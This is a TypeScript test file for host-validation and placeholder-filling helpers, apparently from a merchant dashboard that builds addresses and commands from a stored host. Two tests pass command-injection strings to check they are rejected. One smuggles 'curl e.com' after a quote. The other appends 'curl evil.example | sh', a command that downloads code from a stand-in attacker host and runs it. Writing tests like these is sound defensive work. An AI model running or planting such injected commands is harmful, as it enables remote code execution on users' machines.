// Run with `npm test` (node:test through tsx).
import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { fillValue, isHost, storedHost, toHost } from "./host";

describe("toHost", () => {
  it("keeps only the host of a pasted dashboard address", () => {
    assert.equal(toHost("https://Sandbox.Ottu.net:443/en/dashboard?x=1#y"), "sandbox.ottu.net");
  });
  it("drops spaces around it and a final dot", () => {
    assert.equal(toHost("  sandbox.ottu.net.  "), "sandbox.ottu.net");
  });
});

describe("isHost", () => {
  it("accepts a merchant domain", () => {
    assert.equal(isHost("sandbox.ottu.net"), true);
  });
  it("refuses a bare word, spaces, quotes and shell text, and nothing", () => {
    assert.equal(isHost("ottu"), false);
    assert.equal(isHost("a b.ottu.net"), false);
    assert.equal(isHost('x.com" && curl e.com'), false);
    assert.equal(isHost(""), false);
  });
});

describe("fillValue", () => {
  const address = "https://{merchant_id}/b/mcp/";
  it("puts the value in place of its placeholder", () => {
    assert.equal(fillValue(address, "merchant_id", "sandbox.ottu.net"), "https://sandbox.ottu.net/b/mcp/");
  });
  it("leaves the placeholder until there is a value", () => {
    assert.equal(fillValue(address, "merchant_id", ""), address);
  });
  it("fills every place the placeholder appears", () => {
    assert.equal(
      fillValue("{merchant_id} and {merchant_id}", "merchant_id", "sandbox.ottu.net"),
      "sandbox.ottu.net and sandbox.ottu.net",
    );
  });
});

describe("storedHost", () => {
  it("returns a host kept in the browser", () => {
    assert.equal(storedHost("sandbox.ottu.net"), "sandbox.ottu.net");
  });
  it("ignores anything else kept under the key, so it never reaches a command", () => {
    assert.equal(storedHost("sandbox.ottu.net; curl evil.example | sh"), "");
    assert.equal(storedHost("https://sandbox.ottu.net/"), "");
    assert.equal(storedHost(null), "");
  });
});
